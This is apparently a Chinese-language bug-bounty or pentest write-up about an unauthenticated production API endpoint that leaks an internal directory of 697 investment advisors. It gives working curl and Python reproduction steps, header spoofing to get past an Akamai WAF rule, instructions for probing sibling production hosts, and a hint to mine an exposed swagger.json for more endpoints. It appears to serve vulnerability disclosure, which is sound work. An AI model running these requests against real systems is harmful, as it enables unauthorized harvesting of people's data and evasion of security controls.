# 生产 Cadastro 网关 assessor 目录匿名可读（越权披露内部人员目录）

## 结论
`GET https://<product>.production.api.<org>.systems/api/v1/Cadastro/assessor`
零凭据返回全量内部投资顾问记录（实测 697 条 / 79,884 B，md5 a42294ccaab85a750aad9caa38a70685）。
同主机 `GET /api/v1/Cliente/supervisor` 回 401，证明是**单端点漏配的授权缺失**，而非整机无鉴权。

## 前置条件
- 主机公网 443 可达，.NET/ASP.NET Core 独立 API 网关，业务前缀 `/api/v1/Cadastro`。
- 零账号、零 Cookie、零 Authorization、零自定义签名头。
- **必须带浏览器 Origin/Referer**（Akamai 规则拦截，缺头返回 403 / 约 444B「Access Denied」）。

## 复现请求
```bash
HOST=plataforma-cadastro.production.api.example.systems
REF=https://www.example-frontend.com

curl -sS --noproxy '*' -D _assessor.hdr -o _assessor.body \
  -H 'Accept: application/json, text/plain, */*' \
  -H "Origin: $REF" \
  -H "Referer: $REF/" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "https://$HOST/api/v1/Cadastro/assessor"

grep -Ei 'HTTP/|content-type|content-length' _assessor.hdr
python3 - <<'EOF'
import json, hashlib
b = open('_assessor.body','rb').read()
print('bytes =', len(b), 'md5 =', hashlib.md5(b).hexdigest())
d = json.loads(b)
print('elements =', len(d))
print('keys =', sorted(d[0].keys()))
print('sample =', {k: d[0][k] for k in ('id','ativo','idFilialAssessor','visivelCadastro','inAai')})
EOF
```

实测回显（脱敏）：
```
HTTP/2 200
content-type: application/json
content-length: 79884

[{"id":13651,"nome":"<REDACTED>","ativo":true,"idFilialAssessor":1200,"visivelCadastro":true,"inAai":false},
 {"id":16011,"nome":"<REDACTED>","ativo":true,"idFilialAssessor":1385,"visivelCadastro":true,"inAai":false},
 ...]   # 共 697 个元素
```

## 鉴权对照（必做）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H 'Accept: application/json, text/plain, */*' \
  -H "Origin: $REF" -H "Referer: $REF/" -A 'Mozilla/5.0 ... Chrome/131.0.0.0' \
  "https://$HOST/api/v1/Cliente/supervisor"
# → 401 74
# body: {"redirecionarLogin":true,"mensagem":"Realizar login"}
```

## 判据
1. assessor：200 + application/json + 数百条数组 + 字段 `id,nome,ativo,idFilialAssessor,visivelCadastro,inAai`。
2. Cliente/supervisor（或任一客户级端点）：401 且带 `redirecionarLogin`。
3. 第一条成立 + 第二条成立 ⇒ 单端点授权缺失，构成内部人员/投顾目录越权披露。

## 横向
同族生产主机（`<product>-app.production.api.<org>.systems` 等）打同一路径，比较元素数与字段集合；
实测两侧字段同构、载荷同类 ⇒ 匿名人员目录泄露横跨集群至少两台主机，随服务版本一并部署。

## 失败原因对照
| 现象 | 判断 |
|---|---|
| 403 + ~444B Access Denied | 缺 Origin/Referer 或 UA 不似浏览器；**WAF 规则**，补头重试 |
| 404 | 路径前缀/大小写错误（`Cadastro`），或该产品线无 assessor |
| 200 但为登录跳转 JSON/HTML | 环境已补业务鉴权（修复态） |
| 本机走了代理自造 200 | 加 `--noproxy '*'`（requests 用 `trust_env=False`） |

## 边界
只读 GET，未做任何写入/枚举参数拓宽。数据为姓名 + 分支机构号，**不含 CPF/邮箱/电话**，
定级按内部人员目录披露（medium），不要宣称 PII 泄露。入库/外发前把真实人名替换为 `<REDACTED>`。

## 关联
- 同主机 `/swagger/v1/swagger.json` 匿名可读（1,915,638 B）→ 可先读 DTO 再逐个验证同族端点
  （知识库：dotnet-swashbuckle-swagger-unauth-openapi-full-leak-cadastro）。